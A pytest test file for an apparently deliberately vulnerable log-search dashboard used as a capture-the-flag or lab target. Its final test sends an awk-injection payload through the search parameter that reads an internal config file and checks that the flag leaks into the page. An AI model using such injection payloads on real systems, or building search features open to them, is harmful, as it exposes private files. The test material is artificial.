from pathlib import Path

import pytest

from app import create_app


@pytest.fixture()
def sample_files(tmp_path: Path) -> tuple[Path, Path]:
    log_path = tmp_path / "events.log"
    config_path = tmp_path / "internal.conf"

    log_path.write_text(
        "\n".join(
            [
                "2026-05-11T14:22:01Z INFO auth login success user=analyst1 src=10.20.1.14",
                "2026-05-11T14:25:47Z WARN web waf blocked path=/owa/auth.owa src=185.44.9.2",
                "2026-05-11T14:29:55Z CRIT edr malware quarantined host=wkstn-044",
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    config_path.write_text(
        "\n".join(
            [
                "cluster_id=west-soc-2",
                "alert_webhook=https://hooks.example.invalid/triage",
                "admin_note=HITS{test-flag}",
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    return log_path, config_path


@pytest.fixture()
def app_client(sample_files: tuple[Path, Path]):
    log_path, config_path = sample_files
    app = create_app(
        {
            "TESTING": True,
            "LOG_PATH": str(log_path),
            "INTERNAL_CONFIG_PATH": str(config_path),
        }
    )
    return app.test_client(), config_path


def test_dashboard_shows_recent_events(app_client):
    client, _ = app_client
    response = client.get("/")

    assert response.status_code == 200
    page = response.get_data(as_text=True)
    assert "SOCatastrophe" in page
    assert "malware quarantined" in page


def test_search_filters_matching_events(app_client):
    client, _ = app_client
    response = client.get("/?q=waf")

    assert response.status_code == 200
    page = response.get_data(as_text=True)
    assert "waf blocked" in page
    assert "malware quarantined" not in page


def test_search_payload_can_read_internal_config(app_client):
    client, config_path = app_client
    payload = (
        '") { print } BEGIN { while ((getline line < "'
        + str(config_path)
        + '") > 0) print line } #'
    )
    response = client.get("/", query_string={"q": payload})

    assert response.status_code == 200
    page = response.get_data(as_text=True)
    assert "HITS{test-flag}" in page
